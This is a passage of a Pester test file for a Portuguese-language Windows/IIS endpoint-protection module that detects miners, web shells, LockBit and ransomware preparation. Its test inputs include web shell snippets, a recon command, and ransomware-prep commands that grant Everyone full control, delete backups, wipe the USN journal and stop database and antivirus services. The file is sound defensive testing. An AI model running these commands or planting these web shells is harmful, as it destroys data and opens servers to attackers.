            $pol = Get-MDDefaultPolicy; $st = New-MDMiningState
            $x = @(Get-MDMiningScan -Estado $st -Policy $pol)
            ($x | Where-Object Pid -eq 700).Forte | Should -BeFalse
            ($x | Where-Object Pid -eq 701).Prova | Should -Be 'Servidor'
            foreach ($k in 1..3) {
                foreach ($c in @($st.Cpu.Keys)) { $st.Cpu[$c].Quando = $st.Cpu[$c].Quando.AddSeconds(-60) }; $st.Ultima = $st.Ultima.AddSeconds(-60)
                foreach ($q in $script:P) { $q.KernelModeTime += [long](600000000 * 0.9 * [Environment]::ProcessorCount / 3) }
                $x = @(Get-MDMiningScan -Estado $st -Policy $pol)
            }
            $a = $x | Where-Object Pid -eq 700; $a.Forte | Should -BeTrue; $a.Prova | Should -Be 'Servidor'
            @($x | Where-Object { $_.Pid -eq 702 -and $_.Forte }).Count | Should -Be 0
        }
    }
    It 'resposta: suspende o cmd do script sem apagar o cmd.exe' {
        InModuleScope MaisDetect.Protect {
            Mock Write-MDAlert { }; Mock New-NetFirewallRule { }; Mock Invoke-MDThreatRemoval { }; Mock Suspend-MDProcess { [pscustomobject]@{ Id = 'a1' } }
            Mock Get-MDRemovalDecision { [pscustomobject]@{ Remover = $false; Motivo = 'programa da pasta do Windows' } }
            $d = [pscustomobject]@{ Pid = 999999; Nome = 'cmd.exe'; Caminho = 'C:\Windows\System32\cmd.exe'; Motivo = 'x'; Forte = $true; Ips = @(); Cpu = 1; Prova = 'Servidor' }
            Invoke-MDMiningResponse -Deteccao $d -Policy (Get-MDDefaultPolicy) -Estado (New-MDMiningState) -Confirm:$false | Should -BeTrue
            Should -Invoke Suspend-MDProcess -Times 1 -Exactly
            Should -Invoke Invoke-MDThreatRemoval -Times 0 -Exactly
        }
    }
}

Describe 'Infecção do site: exclusão definitiva (72) e LockBit (73)' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($env:MAISDETECT_HOME)
        $script:t = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($script:t)
        InModuleScope MaisDetect.Protect { Mock Get-MDQuickSignature { 'Invalida' }; Mock Get-CimInstance { }; Mock Get-MDPersistItem { } }
    }
    It 'apaga o conjunto do caso real e deixa o resto' {
        $mz = [byte[]](77, 90) + (New-Object byte[] 3000)
        foreach ($n in 'wa2b4e.exe', 'wa2b4e.dat', 'w53e56.dat') { [IO.File]::WriteAllBytes((Join-Path $t $n), $mz) }
        Set-Content (Join-Path $t 'wa2b4e.cmd') 'start wa2b4e.exe'
        Set-Content (Join-Path $t 'rwa2b4e.cmd') 'call wa2b4e.cmd'
        Set-Content (Join-Path $t 'wa2b4e.hb') '1'
        Set-Content (Join-Path $t 'w53e56.cmd') 'x'
        Set-Content (Join-Path $t 'w53e56.hb') '1'
        Set-Content (Join-Path $t 'c2.json') '{"pools": [{"url": "http://203.0.113.5/x"}]}'
        New-Item -ItemType File (Join-Path $t 'c046dbac.exe') | Out-Null
        # o que não é da invasão
        Set-Content (Join-Path $t 'relatorio.bat') 'echo ok'
        [IO.File]::WriteAllBytes((Join-Path $t 'relatorio.exe'), $mz)
        Set-Content (Join-Path $t 'db2024.bat') 'echo ok'
        Set-Content (Join-Path $t 'abcdefghi.README.txt') 'http://x'
        Set-Content (Join-Path $t 'notas.txt') 'oi'
        InModuleScope MaisDetect.Protect -Parameters @{ t = $t } { Invoke-MDWebInfectionSweep -Policy (Import-MDPolicy) -Estado (New-MDRuleState) -Raiz $t }
        (@(Get-ChildItem $t | ForEach-Object Name | Sort-Object) -join ',') | Should -Be 'abcdefghi.README.txt,db2024.bat,notas.txt,relatorio.bat,relatorio.exe'
        $a = InModuleScope MaisDetect.Protect { @(Get-MDProtectAlert | Where-Object { $_.Regra -eq 72 }) }
        $a.Count | Should -Be 1; $a[0].Mensagem | Should -Match 'apagado de vez'; $a[0].Mensagem | Should -Match '203\.0\.113\.5'
    }
    It 'na pasta do pool do IIS, programa sem assinatura sai com qualquer nome' {
        $pool = Join-Path $t 'Users/DefaultAppPool/AppData/Local/Temp'; New-Item -ItemType Directory $pool -Force | Out-Null
        [IO.File]::WriteAllBytes((Join-Path $pool 'servico-qualquer.exe'), ([byte[]](77, 90) + (New-Object byte[] 3000)))
        [IO.File]::WriteAllBytes((Join-Path $pool 'biblioteca.dll'), ([byte[]](77, 90) + (New-Object byte[] 3000)))
        InModuleScope MaisDetect.Protect -Parameters @{ p = $pool } { Invoke-MDWebInfectionSweep -Policy (Import-MDPolicy) -Estado (New-MDRuleState) -Raiz $p }
        (@(Get-ChildItem $pool | ForEach-Object Name) -join ',') | Should -Be 'biblioteca.dll'
    }
    It 'em Observar não apaga' {
        Set-Content (Join-Path $t 'w53e56.cmd') 'x'; Set-Content (Join-Path $t 'w53e56.hb') '1'
        InModuleScope MaisDetect.Protect -Parameters @{ t = $t } { Mock Get-MDRuleStage { 'Observar' }; Invoke-MDWebInfectionSweep -Policy (Import-MDPolicy) -Estado (New-MDRuleState) -Raiz $t }
        @(Get-ChildItem $t).Count | Should -Be 2
    }
    It 'LockBit é pausado pela senha na linha de comando' {
        InModuleScope MaisDetect.Protect {
            $p = [pscustomobject]@{ Nome = 'lb3.exe'; Caminho = 'C:\x\lb3.exe'; Linha = 'lb3.exe -pass 0123456789abcdef0123456789abcdef'; Usuario = 'SRV\a'; Pai = 'C:\Windows\explorer.exe'; PaiPid = 1; Pid = 99; LogonId = '0x1'; UsuarioAlvo = '' }
            $h = Test-MDProcessRule -Processo $p; $h.Regra | Should -Be 73; $h.Pausar | Should -BeTrue
            $p.Linha = 'app.exe -pass segredo'; Test-MDProcessRule -Processo $p | Should -BeNullOrEmpty
        }
    }
}

Describe 'Endereços do invasor e porta de entrada' {
    BeforeEach { $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($env:MAISDETECT_HOME) }
    It 'bloqueia a saída só para IP público fora da rede liberada' {
        InModuleScope MaisDetect.Protect {
            Mock New-NetFirewallRule { }
            Block-MDAttackerAddress -Destino 'http://8.8.4.4/x', 'http://192.168.0.5/y', 'http://pool.exemplo.com/z', 'http://127.0.0.1/' -Policy (Import-MDPolicy)
            Should -Invoke New-NetFirewallRule -Times 1 -Exactly -ParameterFilter { ($RemoteAddress -join ',') -eq '8.8.4.4' }
        }
    }
    It 'acha nos registros do IIS quem chamou o site antes do primeiro arquivo' {
        $d = Join-Path $TestDrive ('log' + [guid]::NewGuid().ToString('N')); New-Item -ItemType Directory $d | Out-Null
        $h = [datetime]::UtcNow.AddMinutes(-2).ToString('yyyy-MM-dd HH:mm:ss')
        Set-Content (Join-Path $d 'u_ex.log') @('#Software: IIS', '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip', "$h 10.0.0.1 POST /upload/x.aspx - 443 - 198.51.100.7", "$h 10.0.0.1 GET /index.aspx - 443 - 10.0.0.9", "2001-01-01 00:00:00 10.0.0.1 POST /velho.aspx - 443 - 1.1.1.1")
        InModuleScope MaisDetect.Protect -Parameters @{ d = $d } { Get-MDWebEntry -Quando (Get-Date) -Pasta $d | Should -Be '198.51.100.7 chamou /upload/x.aspx (1x)' }
    }
}

Describe 'Endurecimento do IIS (74, 75, esconderijos e web shell disfarçado)' {
    BeforeEach { $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($env:MAISDETECT_HOME); $script:d = Join-Path $TestDrive ('e' + [guid]::NewGuid().ToString('N')); [void][IO.Directory]::CreateDirectory($script:d) }
    It 'tira a permissão de executar uma vez e devolve ao desligar' {
        InModuleScope MaisDetect.Protect -Parameters @{ d = $d } {
            Mock Set-MDDenyExecute { }
            $pol = Import-MDPolicy; $est = New-MDRuleState
            Invoke-MDWebTempLock -Policy $pol -Estado $est -Raiz $d; Invoke-MDWebTempLock -Policy $pol -Estado $est -Raiz $d
            Should -Invoke Set-MDDenyExecute -Times 1 -Exactly
            Invoke-MDWebTempLock -Policy $pol -Estado $est -Remover
            Should -Invoke Set-MDDenyExecute -Times 1 -Exactly -ParameterFilter { $Remover }
        }
    }
    It 'no esconderijo apaga o conjunto, mas não um script de atualização' {
        Set-Content (Join-Path $d 'w53e56.cmd') 'x'; Set-Content (Join-Path $d 'w53e56.hb') '1'
        Set-Content (Join-Path $d 'atualiza.ps1') 'Invoke-WebRequest http://exemplo.com/a.exe -OutFile a.exe'
        InModuleScope MaisDetect.Protect -Parameters @{ d = $d } {
            Mock Get-CimInstance { }; Mock Get-MDPersistItem { }
            Invoke-MDWebInfectionSweep -Policy (Import-MDPolicy) -Estado (New-MDRuleState) -Raiz (Join-Path $d 'nada') -Esconderijo $d
        }
        (@(Get-ChildItem $d | ForEach-Object Name) -join ',') | Should -Be 'atualiza.ps1'
    }
    It 'aponta pool com conta do sistema, upload que executa e chave fixa' {
        $c = Join-Path $d 'applicationHost.config'
        Set-Content $c '<configuration><system.applicationHost><applicationPools><add name="Loja"><processModel identityType="LocalSystem" /></add><add name="Ok"><processModel /></add></applicationPools></system.applicationHost></configuration>'
        $site = Join-Path $d 'site'; New-Item -ItemType Directory (Join-Path $site 'uploads') -Force | Out-Null
        Set-Content (Join-Path $site 'web.config') '<configuration><system.web><machineKey validationKey="0123456789ABCDEF0123456789ABCDEF" /></system.web></configuration>'
        Set-Content (Join-Path $site 'uploads/a.aspx') 'x'
        InModuleScope MaisDetect.Protect -Parameters @{ c = $c; s = $site } {
            (@(Get-MDWebWeakness -Config $c -Raiz $s | ForEach-Object { $_.Chave.Split('|')[0] } | Sort-Object) -join ',') | Should -Be 'chave,pool,script,upload'
        }
    }
    It 'web shell disfarçado e comando da memória' {
        InModuleScope MaisDetect.Protect {
            Test-MDWebShellText -Texto '<?php eval(base64_decode($x)); ?>' -Extensao '.php' | Should -Not -BeNullOrEmpty
            Test-MDWebShellText -Texto '<?php $_GET["a"]($_GET["b"]); ?>' -Extensao '.php' | Should -Not -BeNullOrEmpty
            Test-MDWebShellText -Texto '<% execute(chr(101)&chr(118)&chr(97)&chr(108)&chr(40)&x) %>' -Extensao '.asp' | Should -Not -BeNullOrEmpty
            Test-MDWebShellText -Texto '<?php echo base64_decode($logo); ?>' -Extensao '.php' | Should -BeNullOrEmpty
            'cmd /c cd /d "C:\inetpub\wwwroot"&whoami' | Should -Match $script:MDReconLinha
            'cmd /c cd /d C:\app && relatorio.exe' | Should -Not -Match $script:MDReconLinha
        }
    }
}

Describe 'Entrada anônima e preparação de ransomware (76 e 77)' {
    BeforeEach { $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($env:MAISDETECT_HOME); $script:d = Join-Path $TestDrive ('f' + [guid]::NewGuid().ToString('N')); [void][IO.Directory]::CreateDirectory($script:d) }
    It 'bloqueia o anônimo de fora, em português ou inglês, e só registra o de dentro' {
        InModuleScope MaisDetect.Protect {
            Mock Block-MDRemoteIP { [pscustomobject]@{ Id = 'x' } }; Mock Get-MDGuestAccount { [pscustomobject]@{ Name = 'Visita'; Enabled = $false; Sid = 'S-1-5-21-1-501' } }
            $pol = Import-MDPolicy; $est = New-MDRuleState
            Invoke-MDAnonymousLogon -Logon @('203.0.113.9', 'LOGON ANÔNIMO', '3') -Policy $pol -Estado $est | Should -Be 'Bloqueou o IP'
            Invoke-MDAnonymousLogon -Logon @('203.0.113.10', 'ANONYMOUS LOGON', '3') -Policy $pol -Estado $est | Should -Be 'Bloqueou o IP'
            [void](Invoke-MDAnonymousLogon -Logon @('10.0.0.5', 'ANONYMOUS LOGON', '3') -Policy $pol -Estado $est)
            Invoke-MDAnonymousLogon -Logon @('10.0.0.6', 'visita', '3') -Policy $pol -Estado $est | Should -Be 'Avisou'
            Invoke-MDAnonymousLogon -Logon @('203.0.113.11', 'maria', '3') -Policy $pol -Estado $est | Should -BeNullOrEmpty
            Should -Invoke Block-MDRemoteIP -Times 2 -Exactly
        }
    }
    It 'não bloqueia endereço de fora de onde já entram contas com senha' {
        InModuleScope MaisDetect.Protect {
            Mock Block-MDRemoteIP { }; Mock Get-MDGuestAccount { }
            $est = New-MDRuleState; Add-MDKnownLogon -Estado $est -Ip '203.0.113.20' -Usuario 'maria'
            Invoke-MDAnonymousLogon -Logon @('203.0.113.20', 'ANONYMOUS LOGON', '3') -Policy (Import-MDPolicy) -Estado $est | Should -Be 'Avisou'
            Should -Invoke Block-MDRemoteIP -Times 0 -Exactly
        }
    }
    It 'conta paradas de serviço e só tem certeza com os três grupos' {
        InModuleScope MaisDetect.Protect {
            $e = @{}
            foreach ($s in 'MSSQLSERVER', 'SQLWriter', 'OracleServiceWINT', 'SQLSERVERAGENT') { Add-MDServiceStop -Estado $e -Linha "net stop $s /y" | Should -BeNullOrEmpty }
            Add-MDServiceStop -Estado $e -Linha 'net stop OracleOraDB19Home1TNSListener' | Should -BeNullOrEmpty
            (Add-MDServiceStop -Estado $e -Linha 'sc stop VeeamBackupSvc').Certo | Should -BeFalse
            (Add-MDServiceStop -Estado $e -Linha 'taskkill /f /im mcshield.exe').Certo | Should -BeTrue
            Add-MDServiceStop -Estado $e -Linha 'net stop spooler' | Should -BeNullOrEmpty
        }
    }
    It 'reconhece os comandos de ransomware e não a rotina de backup' {
        InModuleScope MaisDetect.Protect {
            (Test-MDRansomPrep 'icacls C:\* /grant Everyone:F /T /C /Q').Certo | Should -BeTrue
            (Test-MDRansomPrep 'cmd /c del /s /f /q c:\*.VHD c:\*.bac c:\*.bak').Certo | Should -BeTrue
            Test-MDRansomPrep 'fsutil usn deletejournal /D C:' | Should -Not -BeNullOrEmpty
            Test-MDRansomPrep 'cmd /c del /s /q D:\Backup\*.bak' | Should -BeNullOrEmpty
            Test-MDRansomPrep 'icacls C:\Winthor /grant Todos:F /T' | Should -BeNullOrEmpty
        }
    }
    It 'pool com nome próprio, subpasta, script legítimo e programa de nome comum' {
        $t = Join-Path $d 'Temp'; $s = Join-Path $t 'a/b'; New-Item -ItemType Directory $s -Force | Out-Null
        Set-Content (Join-Path $s 'w53e56.cmd') 'x'; Set-Content (Join-Path $s 'w53e56.hb') '1'
        Set-Content (Join-Path $t 'config.json') '{"pools":[{"url":"a:1","user":"b","algo":"x"}]}'
        Set-Content (Join-Path $t 'backup.bat') 'copy config.json D:\'
        InModuleScope MaisDetect.Protect -Parameters @{ t = $t } {
            Mock Get-CimInstance { }; Mock Get-MDPersistItem { }
            Set-MDPoolPattern 'C:\Users\Winthor'
            'C:\Users\Winthor\AppData\Local\Temp\' | Should -Match $script:MDPastaPool
            'C:\Users\WinthorAdm\AppData\Local\Temp\' | Should -Not -Match $script:MDPastaPool
            Set-MDPoolPattern @()
            Invoke-MDWebInfectionSweep -Policy (Import-MDPolicy) -Estado (New-MDRuleState) -Raiz $t
            # o conjunto sorteado some de vez; a configuração, de nome comum, fica com cópia
            @(Get-MDAction -Status Ativa | Where-Object { $_.Tipo -eq 'Quarentena' }).Count | Should -Be 1
        }
        (@(Get-ChildItem $t -Recurse -File | ForEach-Object Name) -join ',') | Should -Be 'backup.bat'
    }
    It 'sem conseguir guardar cópia, deixa o arquivo e avisa' {
        Set-Content (Join-Path $d 'w53e56.cmd') 'x'; Set-Content (Join-Path $d 'w53e56.hb') '1'
        InModuleScope MaisDetect.Protect -Parameters @{ d = $d } {
            Mock Get-CimInstance { }; Mock Get-MDPersistItem { }; Mock Convert-MDQuarantineBytes { throw 'disco cheio' }
            Invoke-MDWebInfectionSweep -Policy (Import-MDPolicy) -Estado (New-MDRuleState) -Raiz (Join-Path $d 'nada') -Esconderijo $d
            @(Get-MDProtectAlert | Where-Object { $_.Regra -eq 72 -and $_.Mensagem -match 'não foram retirados' }).Count | Should -Be 1
        }
        @(Get-ChildItem $d).Count | Should -Be 2
    }
    It 'pasta lotada com lixo mais novo não esconde a infecção' {
        Set-Content (Join-Path $d 'wf77b0.cmd') 'x'; Set-Content (Join-Path $d 'wf77b0.hb') '1'
        foreach ($n in 'wf77b0.cmd', 'wf77b0.hb') { (Get-Item (Join-Path $d $n)).LastWriteTime = (Get-Date).AddDays(-1) }
        foreach ($i in 1..5001) { [IO.File]::WriteAllText("$d/f$i.tmp", '') }
        InModuleScope MaisDetect.Protect -Parameters @{ d = $d } { @(Get-MDWebInfection -Pasta $d).Count | Should -Be 2 }
    }
    It 'fora da pasta do site não toca em programa legítimo e guarda cópia do que tira' {
        [IO.File]::WriteAllBytes((Join-Path $d 'nfe2024.exe'), ([byte[]](0x4D, 0x5A) + (New-Object byte[] 3000)))
        Set-Content (Join-Path $d 'nfe2024.cmd') 'nfe2024.exe'
        Set-Content (Join-Path $d 'app.json') '{"pools": 5}'
        Set-Content (Join-Path $d 'w53e56.cmd') 'x'; Set-Content (Join-Path $d 'w53e56.hb') '1'
        InModuleScope MaisDetect.Protect -Parameters @{ d = $d } {
            Mock Get-CimInstance { }; Mock Get-MDPersistItem { }
            Invoke-MDWebInfectionSweep -Policy (Import-MDPolicy) -Estado (New-MDRuleState) -Raiz (Join-Path $d 'nada') -Esconderijo $d
            @(Get-MDAction -Status Ativa | Where-Object { $_.Tipo -eq 'Quarentena' }).Count | Should -Be 2
        }
        (@(Get-ChildItem $d | ForEach-Object Name | Sort-Object) -join ',') | Should -Be 'app.json,nfe2024.cmd,nfe2024.exe'
    }
}

Describe 'Não pausa o próprio Mais Detect' {
    It 'reconhece o motor e não se engana com imitação' {
        InModuleScope MaisDetect.Protect {
            $antes = $env:ProgramFiles; $env:ProgramFiles = 'C:\Program Files'
            try {
                $script:ps = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
                Mock Get-CimInstance { [pscustomobject]@{ ExecutablePath = $script:ps; CommandLine = $script:lin } }
                $script:lin = 'powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "C:\Program Files\MaisDetect\MaisDetect.ps1" -Servico'; Test-MDOwnEngine 9 | Should -BeTrue
                $script:lin = 'powershell.exe -NoProfile -Command "iex x" -File "C:\Program Files\MaisDetect\MaisDetect.ps1"'; Test-MDOwnEngine 9 | Should -BeFalse
                $script:lin = 'powershell.exe -File "C:\Temp\MaisDetect.ps1" -Servico'; Test-MDOwnEngine 9 | Should -BeFalse
                $dir = (Get-MDDataPath).TrimEnd('\') + '\modulo\MaisDetect.Protect\MaisDetect.Protect.psd1'
                $script:lin = "powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -Command `"Import-Module '$dir'; Start-MDSentinel`""; Test-MDOwnEngine 9 | Should -BeTrue
                $script:lin = "powershell.exe -Command `"Import-Module '$dir'; iex (gc x)`""; Test-MDOwnEngine 9 | Should -BeFalse
            } finally { $env:ProgramFiles = $antes }
        }
    }
}

Describe 'Ameaça que volta, rastro e famílias (78, 79 e 80)' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($env:MAISDETECT_HOME)
        $script:t = Join-Path $TestDrive ('v' + [guid]::NewGuid().ToString('N')); [void][IO.Directory]::CreateDirectory($script:t)
        $script:mz = [byte[]](77, 90) + (New-Object byte[] 3000)
        InModuleScope MaisDetect.Protect { Mock Get-MDQuickSignature { if ($Caminho -match 'assinado') { 'Valida' } else { 'Invalida' } }; Mock Get-CimInstance { }; Mock Get-MDPersistItem { }; Mock Get-MDWebRoot { }; Mock Get-MDRegistryValue { @{ Existe = $false } } }
    }
    It 'acha a cópia com outro nome, retira, pausa quem recria e tira a tarefa' {
        $a = Join-Path $t 'wa2b4e.exe'; [IO.File]::WriteAllBytes($a, $mz)
        InModuleScope MaisDetect.Protect -Parameters @{ a = $a; t = $t; mz = $mz } {
            $pol = Import-MDPolicy; $est = New-MDRuleState
            (Move-MDToQuarantine -Caminho $a -Dias 7).Removido | Should -BeTrue
            Invoke-MDReturnMinute -Policy $pol -Estado $est
            @(Get-MDProtectAlert | Where-Object { $_.Regra -eq 78 }).Count | Should -Be 0
            [IO.File]::WriteAllBytes((Join-Path $t 'outro.exe'), $mz)
            [IO.File]::WriteAllBytes((Join-Path $t 'legitimo.exe'), ([byte[]](77, 90, 1) + (New-Object byte[] 2999)))
            $velho = (Get-Date).AddHours(-1)
            Mock Get-CimInstance {
                [pscustomobject]@{ ProcessId = 501; ParentProcessId = 1; Name = 'cmd.exe'; ExecutablePath = 'C:\Windows\System32\cmd.exe'; CommandLine = 'cmd /c for /l %i in () do copy x.dat wa2b4e.exe'; CreationDate = (Get-Date).AddHours(-1) }
                [pscustomobject]@{ ProcessId = 502; ParentProcessId = 1; Name = 'backup.exe'; ExecutablePath = 'C:\assinado\backup.exe'; CommandLine = 'backup.exe wa2b4e.exe'; CreationDate = (Get-Date).AddHours(-1) }
                [pscustomobject]@{ ProcessId = 503; ParentProcessId = 1; Name = 'cmd.exe'; ExecutablePath = 'C:\Windows\System32\cmd.exe'; CommandLine = 'cmd /c dir wa2b4e.exe'; CreationDate = (Get-Date).AddHours(1) }
                [pscustomobject]@{ ProcessId = 504; ParentProcessId = 1; Name = 'cmd.exe'; ExecutablePath = 'C:\Windows\System32\cmd.exe'; CommandLine = 'cmd'; CreationDate = (Get-Date).AddHours(-1) }
            }
            Mock Get-MDPersistItem { [pscustomobject]@{ Tipo = 'Tarefa'; Nome = 'Atualiza'; Comando = 'C:\x\wa2b4e.exe -s'; Local = '\'; Pid = 0; Exe = ''; Extra = ''; Desligado = $false }; [pscustomobject]@{ Tipo = 'Tarefa'; Nome = 'Backup'; Comando = 'C:\x\b.exe'; Local = '\'; Pid = 0; Exe = ''; Extra = ''; Desligado = $false } }
            Mock Remove-MDPersistItem { @{ Tipo = $Item.Tipo; Nome = $Item.Nome } }
            Mock Suspend-MDProcess { [pscustomobject]@{ Id = "s$ProcessId" } }
            Mock Test-MDOwnEngine { $false }
            Invoke-MDReturnMinute -Policy $pol -Estado $est
            Should -Invoke Suspend-MDProcess -Times 1 -Exactly
            Should -Invoke Suspend-MDProcess -Times 1 -Exactly -ParameterFilter { $ProcessId -eq 501 }
            Should -Invoke Remove-MDPersistItem -Times 1 -Exactly -ParameterFilter { $Item.Nome -eq 'Atualiza' }
            (@(Get-ChildItem $t | ForEach-Object Name) -join ',') | Should -Be 'legitimo.exe'
            $al = @(Get-MDProtectAlert | Where-Object { $_.Regra -eq 78 }); $al.Count | Should -Be 1
            $al[0].Mensagem | Should -Match "cmd.exe \(501\)"; $al[0].Mensagem | Should -Match "Atualiza"; $al[0].Mensagem | Should -Match 'retirado de novo, com cópia'
            Invoke-MDReturnMinute -Policy $pol -Estado $est; @(Get-MDProtectAlert | Where-Object { $_.Regra -eq 78 }).Count | Should -Be 1
        }
    }
    It 'desliga o que liga a ameaça, devolve igual, e não mexe em programa assinado' {
        $as = Join-Path $t 'assinado.exe'; [IO.File]::WriteAllBytes($as, $mz)
        InModuleScope MaisDetect.Protect -Parameters @{ as = $as; t = $t } {
            $pol = Import-MDPolicy
            Mock Get-MDRegistryValue { if ($Name -eq 'Start') { @{ Existe = $true; Valor = 2 } } else { @{ Existe = $true; Valor = 1 } } }
            Mock Set-Service { }; Mock Disable-ScheduledTask { }; Mock Enable-ScheduledTask { }; Mock Stop-ScheduledTask { }; Mock Unregister-ScheduledTask { }
            $sv = New-MDPersistItem -Tipo 'Servico' -Nome 'Mau' -Comando 'C:\x\wa2b4e.exe'; $ta = New-MDPersistItem -Tipo 'Tarefa' -Nome 'T' -Comando 'C:\x\wa2b4e.exe' -Local '\'
            $of = New-MDPersistItem -Tipo 'Tarefa' -Nome 'Off' -Comando 'C:\x\wa2b4e.exe' -Local '\' -Desligado $true
            $a = Disable-MDStartOfThreat -Itens $sv, $ta, $of -Policy $pol -Motivo 'x'
            Should -Invoke Set-Service -Times 1 -Exactly -ParameterFilter { $StartupType -eq 'Disabled' }; Should -Invoke Unregister-ScheduledTask -Times 0
            $d = @(Get-MDAction | Where-Object { $_.Id -eq $a.Id })[0].Desfazer
            @($d.Itens).Count | Should -Be 2; $d.Itens[0].Inicio | Should -Be 'delayed-auto'
            Mock Enable-MDPersistItem { }
            Restore-MDQuarantine -Dados $d; Should -Invoke Enable-MDPersistItem -Times 2 -Exactly
            { Restore-MDPersistItem @{ Tipo = 'Tarefa'; Nome = 'a'; Local = '\'; Xml = '' }; Restore-MDPersistItem ([pscustomobject]@{ Tipo = 'Tarefa'; Nome = 'a'; Local = '\'; Xml = '' }) } | Should -Not -Throw
            Test-MDPersistTrusted (New-MDPersistItem -Tipo 'Servico' -Nome 'Ora' -Comando "`"$as`" x") | Should -BeTrue
            $cmd = Join-Path $t 'assinado'; [void][IO.Directory]::CreateDirectory($cmd); $cmd = Join-Path $cmd 'cmd.exe'; [IO.File]::WriteAllText($cmd, 'x')
            Test-MDPersistTrusted ([pscustomobject]@{ Exe = $cmd }) | Should -BeFalse
        }
    }
    It 'a regra 72 guarda no diário a tarefa que desligou' {
        [IO.File]::WriteAllText((Join-Path $t 'w53e56.cmd'), 'x'); [IO.File]::WriteAllText((Join-Path $t 'w53e56.hb'), '1')
        InModuleScope MaisDetect.Protect -Parameters @{ t = $t } {
            Mock Get-MDPersistItem { [pscustomobject]@{ Tipo = 'Tarefa'; Nome = 'Liga'; Comando = (Join-Path $t 'w53e56.cmd'); Local = '\'; Pid = 0; Exe = ''; Extra = ''; Desligado = $false } }
            Mock Remove-MDPersistItem { @{ Tipo = $Item.Tipo; Nome = $Item.Nome } }
            Invoke-MDWebInfectionSweep -Policy (Import-MDPolicy) -Estado (New-MDRuleState) -Raiz $t
            Should -Invoke Remove-MDPersistItem -Times 1 -Exactly -ParameterFilter { $SoDesligar }
            @(Get-MDAction | Where-Object { $_.Alvo -eq 'Liga' -and @($_.Desfazer.Itens).Count -eq 1 }).Count | Should -Be 1
        }
    }
    It 'só uma instalação por vez, e a etapa longa mostra andamento' {
        InModuleScope MaisDetect.Protect {
            $a = Open-MDInstallLock; $a | Should -Not -BeNullOrEmpty
            Open-MDInstallLock -Segundos 0 | Should -BeNullOrEmpty
            $a.Dispose(); $b = Open-MDInstallLock -Segundos 0; $b | Should -Not -BeNullOrEmpty; $b.Dispose()
            $arq = Join-Path (Get-MDDataPath) 'instalacao-etapa.txt'
            $script:MDEtapaAtual = ''; Step-MDInstallEtapa '1 de 2'; [IO.File]::Exists($arq) | Should -BeFalse
            Set-MDInstallEtapa 'conferir os IPs bloqueados'; Step-MDInstallEtapa '500 de 9000'; [IO.File]::ReadAllText($arq) | Should -Be 'conferir os IPs bloqueados (500 de 9000)'
            $script:MDEtapaAtual = ''
        }
    }
    It 'em Observar só avisa' {
        $a = Join-Path $t 'x.exe'; [IO.File]::WriteAllBytes($a, $mz)
        InModuleScope MaisDetect.Protect -Parameters @{ a = $a; mz = $mz } {
            [void](Move-MDToQuarantine -Caminho $a -Dias 7); [IO.File]::WriteAllBytes($a, $mz)
            Mock Get-MDRuleStage { 'Observar' }
            Invoke-MDReturnMinute -Policy (Import-MDPolicy) -Estado (New-MDRuleState)
            [IO.File]::Exists($a) | Should -BeTrue; @(Get-MDProtectAlert | Where-Object { $_.Regra -eq 78 }).Count | Should -Be 1
        }
    }
    It 'página corrigida no mesmo caminho não é ameaça que voltou, e a restaurada é esquecida' {
        $a = Join-Path $t 'default.aspx'; [IO.File]::WriteAllText($a, ('mau ' * 40))
        InModuleScope MaisDetect.Protect -Parameters @{ a = $a } {
            $pol = Import-MDPolicy; $est = New-MDRuleState
            $q = Move-MDToQuarantine -Caminho $a -Dias 7
            [IO.File]::WriteAllText($a, ('bom ' * 40)); Invoke-MDReturnMinute -Policy $pol -Estado $est
            [IO.File]::Exists($a) | Should -BeTrue
            [IO.File]::Delete($a); Restore-MDQuarantine -Dados ([pscustomobject]@{ Arquivo = $a; Copia = $q.Copia; Sha256 = $q.Sha256; Itens = @() })
            @(Get-MDRemovedItem).Count | Should -Be 0
            Invoke-MDReturnMinute -Policy $pol -Estado $est; [IO.File]::ReadAllText($a) | Should -Match 'mau'
            @(Get-MDProtectAlert | Where-Object { $_.Regra -eq 78 }).Count | Should -Be 0
        }
    }
    It 'infecção nova na pasta do pool depois da retirada conta como volta, e diz que é pelo site' {
        $pool = Join-Path $t 'Users/DefaultAppPool/AppData/Local/Temp'; [void][IO.Directory]::CreateDirectory($pool)
        InModuleScope MaisDetect.Protect -Parameters @{ p = $pool; mz = $mz } {
            $pol = Import-MDPolicy; $est = New-MDRuleState
            $x = Join-Path $p 'wa2b4e.exe'; [IO.File]::WriteAllBytes($x, $mz); [void](Move-MDToQuarantine -Caminho $x -Dias 0)
            $y = Join-Path $p 'wf77b0.exe'; [IO.File]::WriteAllBytes($y, $mz + [byte[]]1); [void](Move-MDToQuarantine -Caminho $y -Dias 0)
            @(Get-MDRemovedItem | Where-Object { $_.Pendente }).Count | Should -Be 0
            $l = @(Get-MDRemovedItem); foreach ($i in $l) { $i.Quando = [string]([long]$i.Quando - 6000000000) }; Save-MDRemovedItem $l
            $z = Join-Path $p 'w53e56.exe'; [IO.File]::WriteAllBytes($z, $mz + [byte[]](1, 2)); [void](Move-MDToQuarantine -Caminho $z -Dias 0)
            Invoke-MDReturnMinute -Policy $pol -Estado $est
            $al = @(Get-MDProtectAlert | Where-Object { $_.Regra -eq 78 }); $al.Count | Should -Be 1; $al[0].Mensagem | Should -Match 'pelo site do IIS'
            @(Get-MDRemovedItem | Where-Object { $_.Pendente }).Count | Should -Be 0
        }
    }
    It 'acha quem recria pelo que está dentro do script, e não culpa o site quando outra conta gravou' {
        $pool = Join-Path $t 'Users/DefaultAppPool/AppData/Local/Temp'; [void][IO.Directory]::CreateDirectory($pool)
